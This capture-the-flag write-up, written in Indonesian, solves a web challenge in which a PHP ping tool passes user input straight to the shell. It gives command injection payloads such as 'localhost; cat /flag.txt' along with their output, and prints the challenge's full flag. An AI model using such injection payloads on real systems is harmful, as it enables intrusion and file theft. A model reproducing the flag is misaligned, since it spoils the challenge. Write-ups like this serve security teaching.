# NetPulse — writeup

**Kategori:** web
**Tingkat kesulitan:** medium (250)
**Teknologi:** PHP 8 + Apache
**Vuln:** Remote Code Execution (RCE) via Command Injection

---

## Intended solve path

1. Buka halaman utama → form "Diagnostik Koneksi Host".
2. Isi target apa pun → server menjalankan `ping -c 4 <input> 2>&1`.
3. Sisipkan perintah lain setelah target, misalnya `localhost; cat /flag.txt`.
4. Hasil `cat` menampilkan base64 dari flag.
5. Decode base64 → flag.

Payload:

```
localhost; cat /flag.txt
```

Hasil (terpotong):

```
PING localhost (127.0.0.1) ... bytes of data.
64 bytes from 127.0.0.1 ...
...
TEtTe3JjZV8xc19uMHRfbTRnMWNfZjc5NTg1NjZjZDljZGJjYTczODcyNTdjNzdjNzU3NjB9
```

Decode:

```bash
echo 'TEtTe3JjZV8xc19uMHRfbTRnMWNfZjc5NTg1NjZjZDljZGJjYTczODcyNTdjNzdjNzU3NjB9' | base64 -d
# LKS{rce_1s_n0t_m4g1c_f7958566cd9cdbca7387257c77c75760}
```

---

## Langkah 1 — Recon

Halaman utama (`/`) adalah "Alat Diagnostik Jaringan" dengan satu input:
target host. Setelah submit, respons menampilkan blok "Hasil Perintah" berisi
output ping mentah.

Komentar di source halaman (`CTRL+U`):

```html
<!--
    dev-note (rizky):
    ini cuma wrapper buat perintah ping nya server, input user di-concat
    langsung ke command shell. ... dokumentasi lengkap prosedur "pingsi"
    ada di laci meja &mdash; tepatnya /flag.txt.
-->
```

Dua info penting: (1) input user di-concat langsung ke shell, dan (2) file
berisi flag ada di `/flag.txt`.

## Langkah 2 — Deteksi command injection

Isi target dengan karakter semicolon atau perintah sederhana:

```
localhost; id
```

Output menampilkan baris `uid=33(www-data) gid=33(www-data) ...` setelah hasil
ping → perintah tambahan benar-benar dieksekusi di server. Ini RCE.

## Langkah 3 — Baca flag

`/flag.txt` ada di root container (berada di luar webroot — tidak bisa
diakses langsung via browser). Dari RCE:

```
localhost; cat /flag.txt
```

Yang dieksekusi server:

```sh
ping -c 4 localhost; cat /flag.txt 2>&1
```

Output `cat` menampilkan:

```
TEtTe3JjZV8xc19uMHRfbTRnMWNfZjc5NTg1NjZjZDljZGJjYTczODcyNTdjNzdjNzU3NjB9
```

## Langkah 4 — Decode base64

Isi `/flag.txt` sengaja di-encode base64 (ditulis di bagian Catatan untuk
penjaga soal). Decode:

```bash
echo 'TEtTe3JjZV8xc19uMHRfbTRnMWNfZjc5NTg1NjZjZDljZGJjYTczODcyNTdjNzdjNzU3NjB9' | base64 -d
```

Hasilnya flag.

## Catatan "any IP tapi tercepat localhost"

Payload bekerja dengan target IP publik mana pun (`8.8.8.8; cat /flag.txt`).
Yang membedakan hanyalah waktu: `ping -c 4` menunggu 4 round-trip ke host
tersebut. Menggunakan `localhost` membuat respons hampir instan karena tidak
ada jaringan keluar.

---

## Flag

```
LKS{rce_1s_n0t_m4g1c_f7958566cd9cdbca7387257c77c75760}
```